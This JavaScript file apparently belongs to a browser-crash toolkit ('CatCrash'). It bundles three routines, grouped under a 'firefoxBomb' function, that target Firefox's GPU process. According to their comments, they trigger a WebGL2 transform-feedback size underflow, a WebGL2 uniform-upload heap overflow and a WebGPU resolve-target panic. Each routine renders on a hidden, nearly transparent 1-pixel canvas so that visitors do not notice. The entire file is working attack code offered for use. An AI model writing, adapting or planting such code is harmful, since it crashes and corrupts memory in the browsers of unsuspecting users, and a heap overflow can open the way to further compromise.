(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    // CVE-2026-74941, webgl2 transform feedback capacity underflow
    // shrink the buffer while transform feedback is paused, resume underflows size_t
    function tfCrash() {
        CC.try(function () {
            const canvas = document.createElement('canvas');
            canvas.width = 16;
            canvas.height = 16;
            canvas.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
            document.body.appendChild(canvas);

            const gl = canvas.getContext('webgl2', { antialias: false, depth: false, stencil: false });
            if (!gl) return;

            const vsrc = '#version 300 es\n' +
                'out vec4 v0; out vec4 v1; out vec4 v2; out vec4 v3;\n' +
                'void main(){ float f=float(gl_VertexID); v0=vec4(f); v1=vec4(f+1.0); v2=vec4(f+2.0); v3=vec4(f+3.0); gl_Position=vec4(0.0); gl_PointSize=1.0; }\n';
            const fsrc = '#version 300 es\nprecision highp float; out vec4 o; void main(){ o=vec4(1.0); }\n';

            const mk = function (type, src) {
                const sh = gl.createShader(type);
                gl.shaderSource(sh, src);
                gl.compileShader(sh);
                return sh;
            };

            const prog = gl.createProgram();
            gl.attachShader(prog, mk(gl.VERTEX_SHADER, vsrc));
            gl.attachShader(prog, mk(gl.FRAGMENT_SHADER, fsrc));
            gl.transformFeedbackVaryings(prog, ['v0', 'v1', 'v2', 'v3'], gl.INTERLEAVED_ATTRIBS);
            gl.linkProgram(prog);
            gl.useProgram(prog);

            const tfbuf = gl.createBuffer();
            const tfo = gl.createTransformFeedback();

            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfo);
            gl.bindBufferBase(gl.TRANSFORM_FEEDBACK_BUFFER, 0, tfbuf);
            gl.bufferData(gl.TRANSFORM_FEEDBACK_BUFFER, 16 * 1024 * 1024, gl.STATIC_DRAW);
            gl.enable(gl.RASTERIZER_DISCARD);
            gl.beginTransformFeedback(gl.POINTS);
            gl.drawArrays(gl.POINTS, 0, 100000);
            gl.pauseTransformFeedback();
            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, null);

            gl.bindBuffer(gl.ARRAY_BUFFER, tfbuf);
            gl.bufferData(gl.ARRAY_BUFFER, 16, gl.STATIC_DRAW);
            gl.bindBuffer(gl.ARRAY_BUFFER, null);

            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfo);
            gl.resumeTransformFeedback();

            for (let k = 0; k < 200; k++) {
                if (gl.isContextLost()) break;
                gl.bindBuffer(gl.ARRAY_BUFFER, null);
                gl.drawArrays(gl.POINTS, 0, 10000000);
                gl.getError();
                gl.finish();
            }

            gl.endTransformFeedback();
            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, null);
            gl.finish();

            CC._tf = { gl: gl, canvas: canvas, tfo: tfo, tfbuf: tfbuf, prog: prog };
        });
    }

    // CVE-2026-92014, webgl2 uniform upload heap overflow in the firefox gpu process
    function uniformOverflow() {
        CC.try(function () {
            const canvas = document.createElement('canvas');
            canvas.width = 32;
            canvas.height = 32;
            canvas.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
            document.body.appendChild(canvas);

            const gl = canvas.getContext('webgl2');
            if (!gl) return;

            const vs = gl.createShader(gl.VERTEX_SHADER);
            gl.shaderSource(vs, '#version 300 es\nuniform vec4 u[2];\nvoid main(){gl_Position=u[0]+u[1];}');
            gl.compileShader(vs);

            const fs = gl.createShader(gl.FRAGMENT_SHADER);
            gl.shaderSource(fs, '#version 300 es\nprecision mediump float;out vec4 o;void main(){o=vec4(1.0);}');
            gl.compileShader(fs);

            const p = gl.createProgram();
            gl.attachShader(p, vs);
            gl.attachShader(p, fs);
            gl.linkProgram(p);
            gl.useProgram(p);

            const loc = gl.getUniformLocation(p, 'u');
            const good = new Float32Array([1, 2, 3, 4, 5, 6, 7, 8]);
            gl.uniform4fv(loc, good);

            const big = new Float32Array(4 * 65536);
            for (let i = 0; i < big.length; i++) big[i] = 1.4142;
            gl.uniform4fv(loc, big);
            gl.getError();

            CC._uniform = { gl: gl, canvas: canvas, p: p, big: big };
        });
    }

    // bug 2041915, 2d msaa color attachment + 3d resolve target panics the firefox gpu process
    function resolveTargetCrash() {
        (async function () {
            if (!navigator.gpu) return;
            let adapter;
            try {
                adapter = await navigator.gpu.requestAdapter();
            } catch (e) {
                return;
            }
            if (!adapter) return;

            let device;
            try {
                device = await adapter.requestDevice();
            } catch (e) {
                return;
            }

            CC._gpuKeep = CC._gpuKeep || [];
            CC._gpuKeep.push(device);
            device.lost.catch(function () {});

            try {
                const format = 'rgba8unorm';
                const color = device.createTexture({
                    size: [4, 4, 1],
                    sampleCount: 4,
                    format: format,
                    usage: GPUTextureUsage.RENDER_ATTACHMENT
                });
                const tex = device.createTexture({
                    size: [4, 4, 4],
                    dimension: '3d',
                    format: format,
                    usage: GPUTextureUsage.RENDER_ATTACHMENT | GPUTextureUsage.TEXTURE_BINDING
                });
                CC._gpuKeep.push(color, tex);

                const view = color.createView();
                const resolve = tex.createView({ dimension: '3d' });

                const enc = device.createCommandEncoder();
                const pass = enc.beginRenderPass({
                    colorAttachments: [{
                        view: view,
                        resolveTarget: resolve,
                        loadOp: 'clear',
                        storeOp: 'discard',
                        clearValue: { r: 0, g: 0, b: 0, a: 1 }
                    }]
                });
                pass.end();
                device.queue.submit([enc.finish()]);
            } catch (e) {}
        })();
    }

    CC.firefoxBomb = function () {
        CC.try(tfCrash);
        CC.try(uniformOverflow);
        CC.try(function () { resolveTargetCrash().catch(function () {}); });
    };
})();
